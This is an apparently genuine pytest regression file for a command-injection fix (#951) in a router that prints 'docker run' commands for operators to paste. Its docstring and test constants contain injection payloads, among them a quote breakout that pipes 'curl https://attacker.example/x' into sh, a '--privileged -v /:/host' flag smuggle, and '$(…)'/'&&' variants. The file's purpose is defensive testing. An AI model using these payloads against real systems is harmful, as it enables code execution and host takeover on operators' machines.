"""#951: the generated agent command is a string somebody pastes, so nothing in it may end its argument.

`command.py::generate_docker_command` wrapped every interpolated value in double quotes and escaped
nothing. Three of those values are text the router did not police:

| Value | Where it comes from | Was checked before #951 |
|---|---|---|
| `ENGINE_URL` | a **tunnel** server's `engine_url` | nothing — validation ran only on `connect_mode == direct` |
| `ROUTER_URL` | `public_url`, or the authority of the request that printed it | `public_url` since #780; the request never |
| the image | the `tunnel_image` runtime setting | "non-empty string" |

The review's payload, accepted by `POST /admin/api/v1/servers` for a tunnel row and printed back in the
same response's `docker_command`:

```text
http://127.0.0.1:8000" ; curl https://attacker.example/x | sh #
```

so the command an operator copies off the Servers page ran `curl | sh` as their own user. A second
payload (`x" --privileged -v /:/host "`) asked Docker for the host filesystem instead. The create route
is owner-**or**-admin, so a foreign row's payload also reached an admin's clipboard, and
`GET /{id}/connect-instructions` (#62) re-prints the stored value, so a row written once keeps
reproducing it.

Two layers now hold:

* `proxy/ssrf.validate_tunnel_engine_url` refuses at the write a URL that is not an http(s) URL with a
  host, carries credentials (#275), contains a character a shell acts on, or cannot be parsed by the
  transport (#260). It does **no DNS lookup** — the answer belongs to the inference host (#283), and the
  guard's whole subject is shape, not address.
* `generate_docker_command` runs every value through `shlex.quote`, so a row written before the guard
  existed, or a setting a future version starts interpolating, still cannot become a second command.

`command.container_name` also coerces its base, and `tunnel_ws_url` refuses a `Host` value that is not a
host (falling back to the configured port) rather than writing it into the dial-back address. The
`tunnel_image` and `tunnel_container_name` settings are validated at the write, the same rule #780 and
#781 apply to `public_url` and `log_level`.
"""
from __future__ import annotations

import asyncio
import os
import shlex
import socket
import uuid

import pytest
from fastapi.testclient import TestClient
from sqlmodel import SQLModel, select
from starlette.requests import Request
from structlog.testing import capture_logs

from buncha_ai.command import container_name, generate_docker_command, tunnel_ws_url
from buncha_ai.config import Settings, get_settings
from buncha_ai.db import get_engine, get_session_factory
from buncha_ai.main import app
from buncha_ai.models import ConnectMode, Server, User
from buncha_ai.proxy.ssrf import validate_tunnel_engine_url
from buncha_ai.security import hash_password
from buncha_ai.settings_runtime import reset_runtime_settings

ADMIN_USER = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_USERNAME"]
ADMIN_PASS = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_PASSWORD"]
HARMLESS = "http://127.0.0.1:59999"
DEFAULT_IMAGE = Settings().tunnel_image
DEFAULT_NAME = Settings().tunnel_container_name

# The two payloads from the report. Neither is a URL; both end the `-e ENGINE_URL=…` argument they are
# written into, and the second also asks Docker for the host's filesystem.
BREAKOUT = 'http://127.0.0.1:8000" ; curl https://attacker.example/x | sh #'
DOCKER_FLAGS = 'http://127.0.0.1:8000" --privileged -v /:/host "'


# --------------------------------------------------------------------------- fixtures
def _ensure_admin() -> int:
    async def _go() -> int:
        async with get_engine().begin() as conn:
            await conn.run_sync(SQLModel.metadata.create_all)
        async with get_session_factory()() as session:
            admin = (await session.exec(select(User).where(User.username == ADMIN_USER))).first()
            if admin is None:
                session.add(User(username=ADMIN_USER, password_hash=hash_password(ADMIN_PASS),
                                 is_admin=True))
                await session.commit()
                assert admin.id is not None
                return admin.id
            return admin.id or 0

    return asyncio.run(_go())


def _login(client: TestClient) -> None:
    _ensure_admin()
    client.get("/login")
    r = client.post("/login", data={"username": ADMIN_USER, "password": ADMIN_PASS,
                                    "csrf_token": client.cookies.get("lr_csrf")},
                    follow_redirects=False)
    assert r.status_code == 303


def _row(engine_url: str) -> Server:
    """A tunnel row written directly, as a pre-#951 database would hold it."""
    name = f"inj951-{uuid.uuid4().hex[:10]}"
    owner = _ensure_admin()

    async def _go() -> Server:
        async with get_session_factory()() as session:
            srv = Server(owner_id=owner, name=name, connect_mode=ConnectMode.tunnel,
                         engine_url=engine_url, max_concurrent=1)
            session.add(srv)
            await session.commit()
            await session.refresh(srv)
            return srv

    return asyncio.run(_go())


def _stored_url(name: str) -> str:
    async def _go() -> str:
        async with get_session_factory()() as session:
            srv = (await session.exec(select(Server).where(Server.name == name))).first()
            return "" if srv is None else (srv.engine_url or "")

    return asyncio.run(_go())


def _row_exists(name: str) -> bool:
    async def _go() -> bool:
        async with get_session_factory()() as session:
            return (await session.exec(select(Server).where(Server.name == name))).first() is not None

    return asyncio.run(_go())


def _request_with_host(host: str) -> Request:
    """A request whose authority is ``host``, with no `server` in the scope behind it.

    Starlette reads the authority from the `Host` header and validates it with `_HOST_RE`; when the
    header is refused there is nothing else in scope to use, which is exactly the case
    `tunnel_ws_url` used to turn into `ws:///tunnel`. A real server supplies `scope["server"]`, so this
    fixture pins the narrower path rather than claiming what uvicorn does.
    """
    return Request({"type": "http", "scheme": "http", "method": "POST", "path": "/servers",
                    "query_string": b"", "root_path": "",
                    "headers": [(b"host", host.encode())]})


# --------------------------------------------------------------------------- the quoting layer
@pytest.mark.parametrize("payload", [BREAKOUT, DOCKER_FLAGS],
                         ids=["quote-breakout", "docker-flag-payload"])
def test_a_stored_engine_url_cannot_end_the_argument_it_is_written_into(payload: str) -> None:
    """Read the command the way a shell would: split it, then look for a second command.

    Before the fix this split into `… -e ENGINE_URL=http://127.0.0.1:8000 ; curl … | sh # ghcr.io/…`,
    i.e. the operator's shell ran `curl https://attacker.example/x | sh`.
    """
    command = generate_docker_command(Settings(), "tun-abc", payload, None, "gpu1", 7)
    words = shlex.split(command)
    assert words[-1] == Settings().tunnel_image, "the image must still be the last word"
    env = [words[i + 1] for i, w in enumerate(words) if w == "-e"]
    assert env == [f"ROUTER_URL={tunnel_ws_url(Settings())}", "TUNNEL_TOKEN=tun-abc",
                   f"ENGINE_URL={payload}"], env
    for fragment in (";", "curl", "sh", "--privileged", "-v", "/:/host"):
        assert fragment not in words, f"{fragment!r} became its own argument"


def test_an_ordinary_url_is_left_as_readable_text() -> None:
    """`shlex.quote` adds quotes only where they are needed, so the page still reads normally.

    Without this, the fix could "pass" by mangling every command: the token is asserted bare by
    `tests/test_servers.py`, and an operator copies this string by eye.
    """
    command = generate_docker_command(Settings(), "tun-abc", HARMLESS, None, "gpu1", 7)
    # #1039: a loopback ENGINE_URL is rewritten to host.docker.internal for the default bridge network.
    assert "-e ENGINE_URL=http://host.docker.internal:59999" in command
    assert "'" not in command


def test_an_authority_that_is_not_a_host_does_not_reach_the_command() -> None:
    """`ROUTER_URL` came from the request whenever `public_url` was unset — the default.

    Measured, because the honest version of this claim is narrower than it looks. A raw-socket request
    carrying `Host: x" ; touch pwn #` produced `ws://127.0.0.1:<port>/tunnel`: Starlette parses the
    header with `_HOST_RE`, and a value that does not match falls back to `scope["server"]`. So the
    metacharacters were already refused upstream on this version. What was **not** refused is an
    authority with nothing to validate it — a scope carrying no `server` produced `ws:///tunnel`, a
    command that tells the agent to dial nothing, and another ASGI server is free to fill that field
    with caller text. This is the second layer for that case: the configured port, not a broken URL.

    A well-formed `Host` still chooses the address, by #10.3's rule that a blank `public_url` means
    "derive it from the request I browsed as". That residual is a policy question, not a shape one, and
    is logged as its own ticket.
    """
    settings = Settings(public_url=None)
    command = generate_docker_command(settings, "tun-abc", HARMLESS,
                                      _request_with_host('x" ; touch pwn #'), "gpu1", 7)
    words = shlex.split(command)
    assert "touch" not in words and ";" not in words
    assert f"ROUTER_URL=ws://localhost:{settings.port}/tunnel" in words
    # The legitimate path still works: a real Host header is what a LAN deployment relies on.
    good = generate_docker_command(settings, "tun-abc", HARMLESS,
                                   _request_with_host("router.lan:8000"), "gpu1", 7)
    assert "ROUTER_URL=ws://router.lan:8000/tunnel" in good


def test_a_hostile_image_or_container_name_is_only_text_in_the_command() -> None:
    """The runtime settings reach the same line, so the quoting covers them even if a row predates the guard."""
    settings = Settings(tunnel_image="alpine; touch pwn",
                        tunnel_container_name='base" --privileged -v /:/host')
    command = generate_docker_command(settings, "tun-abc", HARMLESS, None, "gpu1", 7)
    words = shlex.split(command)
    assert words[-1] == "alpine; touch pwn", "quoted as one argument, not split into two commands"
    assert "--privileged" not in words
    name_word = words[words.index("--name") + 1]
    assert name_word == container_name(settings, "gpu1", 7)
    assert " " not in name_word and '"' not in name_word, name_word


# --------------------------------------------------------------------------- the write-time guard
@pytest.mark.parametrize("url", [
    "http://127.0.0.1:8000", "http://localhost:8000/v1", "https://engine.local:8443/v1",
    "http://192.168.1.20:9/", "http://[::1]:8000", "http://gpu-1.example.com:8080/v1?x=1",
    "http://host.with.dots",
])
def test_the_shape_guard_still_accepts_every_normal_engine_address(url: str) -> None:
    """A tunnel agent dials loopback and LAN hosts by design (#283), so nothing address-shaped is refused.

    This is the assertion that keeps the guard from being "validate tunnel rows like direct rows", which
    would break the deployment the tunnel mode exists for.
    """
    validate_tunnel_engine_url(url)


@pytest.mark.parametrize("url,why", [
    (BREAKOUT, "shell metacharacters"),
    (DOCKER_FLAGS, "shell metacharacters"),
    ("http://127.0.0.1:8000 some other arg", "whitespace"),
    ("http://127.0.0.1:8000\n--privileged", "whitespace"),
    ("http://$(curl attacker)/v1", "shell metacharacters"),
    ("http://127.0.0.1:8000\\", "shell metacharacters"),
    ("ftp://127.0.0.1:8000", "scheme must be http or https"),
    ("127.0.0.1:8000", "scheme must be http or https"),
    ("http://user:pw@127.0.0.1:8000", "credentials"),
    ("http:///v1", "must include a host"),
])
def test_the_shape_guard_refuses_text_that_is_not_an_engine_address(url: str, why: str) -> None:
    with pytest.raises(ValueError) as excinfo:
        validate_tunnel_engine_url(url)
    assert why in str(excinfo.value), str(excinfo.value)


def test_the_shape_guard_makes_no_dns_lookup() -> None:
    """The answer belongs to the inference host, so resolving it here would be both wrong and a lever.

    A caller that could put an arbitrary hostname through this router's resolver would have a blind
    outbound lookup primitive on a machine it does not administer.
    """
    def _refuse(*_args, **_kwargs):
        raise AssertionError("the guard resolved a name it has no business resolving")

    original = socket.getaddrinfo
    socket.getaddrinfo = _refuse  # type: ignore[method-assign]
    try:
        validate_tunnel_engine_url("http://does-not-exist.invalid:8000/v1")
    finally:
        socket.getaddrinfo = original  # type: ignore[method-assign]


# --------------------------------------------------------------------------- the doors that write it
@pytest.mark.parametrize("payload", [BREAKOUT, DOCKER_FLAGS],
                         ids=["quote-breakout", "docker-flag-payload"])
def test_the_api_create_refuses_a_tunnel_row_whose_url_is_not_a_url(payload: str) -> None:
    """The create response *is* the clipboard: `docker_command` is printed back immediately."""
    name = f"inj951-api-{uuid.uuid4().hex[:10]}"
    with TestClient(app) as c:
        _login(c)
        r = c.post("/admin/api/v1/servers",
                   json={"name": name, "connect_mode": "tunnel", "engine_url": payload})
        assert r.status_code == 422, r.text
        assert "engine_url" in r.json()["detail"]
    assert not _row_exists(name), "refused at the door, and yet the row exists"


def test_the_api_update_refuses_a_repointed_tunnel_row() -> None:
    """`PATCH /servers/{id}` re-prints the URL too, through *Regenerate token* and connect-instructions."""
    srv = _row(HARMLESS)
    with TestClient(app) as c:
        _login(c)
        r = c.patch(f"/admin/api/v1/servers/{srv.id}", json={"engine_url": BREAKOUT})
        assert r.status_code == 422, r.text
        assert _stored_url(srv.name) == HARMLESS, "the refused URL was stored anyway"
        # A legitimate re-point is still a normal write.
        ok = c.patch(f"/admin/api/v1/servers/{srv.id}", json={"engine_url": "http://127.0.0.1:59998"})
        assert ok.status_code == 200, ok.text
    assert _stored_url(srv.name) == "http://127.0.0.1:59998"


def test_the_register_form_refuses_the_same_payload() -> None:
    """The page is the second door the review named, and the one an operator actually uses."""
    name = f"inj951-form-{uuid.uuid4().hex[:10]}"
    with TestClient(app) as c:
        _login(c)
        c.get("/servers")
        r = c.post("/servers", data={
            "name": name, "display_name": "", "connect_mode": "tunnel", "engine_url": BREAKOUT,
            "csrf_token": c.cookies.get("lr_csrf"),
        }, follow_redirects=False)
        assert r.status_code == 303
        assert r.headers["location"] == "/servers"
    assert not _row_exists(name)


def test_the_server_edit_form_refuses_a_repointed_tunnel_row() -> None:
    srv = _row(HARMLESS)
    with TestClient(app) as c:
        _login(c)
        c.get("/servers")
        r = c.post(f"/servers/{srv.id}", data={
            "name": srv.name, "display_name": "", "engine_url": DOCKER_FLAGS,
            "max_concurrent": "1", "node_type": "auto", "share_scope": "owner",
            "model_access_mode": "blocklist",
            "csrf_token": c.cookies.get("lr_csrf"),
        }, follow_redirects=False)
        assert r.status_code == 303
    assert _stored_url(srv.name) == HARMLESS


def test_a_config_import_entry_cannot_store_a_payload_on_a_tunnel_row() -> None:
    """Both halves of the importer: a new row, and an update to one that already holds a good URL.

    The document an operator can import is the same one they can export, so a payload that lands here
    survives a round trip through a backup and comes back as a command to paste.
    """
    srv = _row(HARMLESS)
    new_name = f"inj951-imp-{uuid.uuid4().hex[:10]}"
    with TestClient(app) as c:
        _login(c)
        with capture_logs() as logs:
            r = c.post("/admin/api/v1/config?format=json", json={"servers": [
                {"name": new_name, "connect_mode": "tunnel", "engine_url": BREAKOUT},
                {"name": srv.name, "engine_url": DOCKER_FLAGS},
            ]})
        assert r.status_code == 200, r.text
        assert r.json()["servers_created"] == 0
        assert r.json()["servers_updated"] == 0
        assert r.json()["servers_skipped"] == 2, r.json()
        assert [e for e in logs if e["event"] == "config_server_skipped"]
    assert not _row_exists(new_name)
    assert _stored_url(srv.name) == HARMLESS


def test_a_grandfathered_row_produces_a_quoted_command_when_reprinted() -> None:
    """The row written before the guard existed: refusing it would strand a working deployment.

    `connect-instructions` re-prints the stored URL (#62) rather than minting a token, so a bad row is
    still handed out — which is why the quoting layer, not only the write-time guard, has to hold.
    """
    srv = _row(BREAKOUT)
    with TestClient(app) as c:
        _login(c)
        r = c.get(f"/admin/api/v1/servers/{srv.id}/connect-instructions")
        assert r.status_code == 200, r.text
        command = r.json()["docker_command"]
        assert "docker run" in command
        words = shlex.split(command)
        assert f"ENGINE_URL={BREAKOUT}" in words, "the value survived as one word, not as a command"
        assert "curl" not in words and ";" not in words


# --------------------------------------------------------------------------- the two settings
@pytest.fixture(autouse=True)
def _settings_at_env_defaults():
    asyncio.run(reset_runtime_settings())
    yield
    asyncio.run(reset_runtime_settings())


@pytest.mark.parametrize("value", [
    "alpine; touch pwn", "alpine && curl https://x | sh", "alpine $(touch pwn)",
    "two words", "", "  ", "alpine`id`",
    # A port does not make a value permissive: the alphabet is the guard, so anything outside it is
    # refused whatever positions the reference is allowed to have (#951's amendment must not widen it).
    "registry:5000/img; touch pwn", "registry:5000/img --privileged", "registry:5000/two words",
    'registry:5000/img" && curl x', "registry:5000/img $(id)", "registry:5000/img\t&& curl x",
    "registry:5000//img", "registry:5000/img:", "registry:5000/img@@sha256:1",
])
def test_the_tunnel_image_setting_refuses_a_value_that_is_not_an_image_reference(value: str) -> None:
    """`tunnel_image` used to accept any string and print itself at the end of every command."""
    with TestClient(app) as c:
        _login(c)
        r = c.put("/admin/api/v1/settings", json={"tunnel_image": value})
        assert r.status_code == 422, f"HTTP {r.status_code}: {value!r} was accepted"
        assert "tunnel_image" in r.json()["detail"]
        assert get_settings().tunnel_image == DEFAULT_IMAGE


@pytest.mark.parametrize("value", [
    "base --privileged", 'base" ; touch pwn', "two words", "", "docker run x", "-x", "_x",
])
def test_the_container_name_setting_refuses_a_value_docker_would_not_accept(value: str) -> None:
    with TestClient(app) as c:
        _login(c)
        r = c.put("/admin/api/v1/settings", json={"tunnel_container_name": value})
        assert r.status_code == 422, f"HTTP {r.status_code}: {value!r} was accepted"
        assert "tunnel_container_name" in r.json()["detail"]
        assert get_settings().tunnel_container_name == DEFAULT_NAME


@pytest.mark.parametrize("key,value", [
    ("tunnel_container_name", "my-agent"),
    ("tunnel_container_name", "Agent.2"),
    ("tunnel_image", "registry.local/my-agent:2"),
    ("tunnel_image", "ghcr.io/a/b:latest@sha256:1234abcd"),
    # A private registry on its own port — the case the review found refused (#951's amendment). Both
    # spellings are what `docker pull` accepts, and both are what an operator with a NAS registry types.
    ("tunnel_image", "ghcr.io:5000/boristsr/buncha-ai-tunnel:latest"),
    ("tunnel_image", "registry.local:5000/image@sha256:1234abcd"),
    ("tunnel_image", "registry.local:5000/team/img:2.1@sha256:1234abcd"),
    ("tunnel_image", "localhost:8080/agent"),
    ("tunnel_image", "10.0.0.9:5000/agent:v1"),
])
def test_normal_values_for_both_settings_still_save(key: str, value: str) -> None:
    """The guard is a shape rule, not a refusal to let an operator name their own image."""
    with TestClient(app) as c:
        _login(c)
        r = c.put("/admin/api/v1/settings", json={key: value})
        assert r.status_code == 200, r.text
        assert getattr(get_settings(), key) == value
        # And the artifact built from it is still the operator's own text.
        command = generate_docker_command(get_settings(), "tun-abc", HARMLESS, None, "gpu1", 7)
        assert value in command
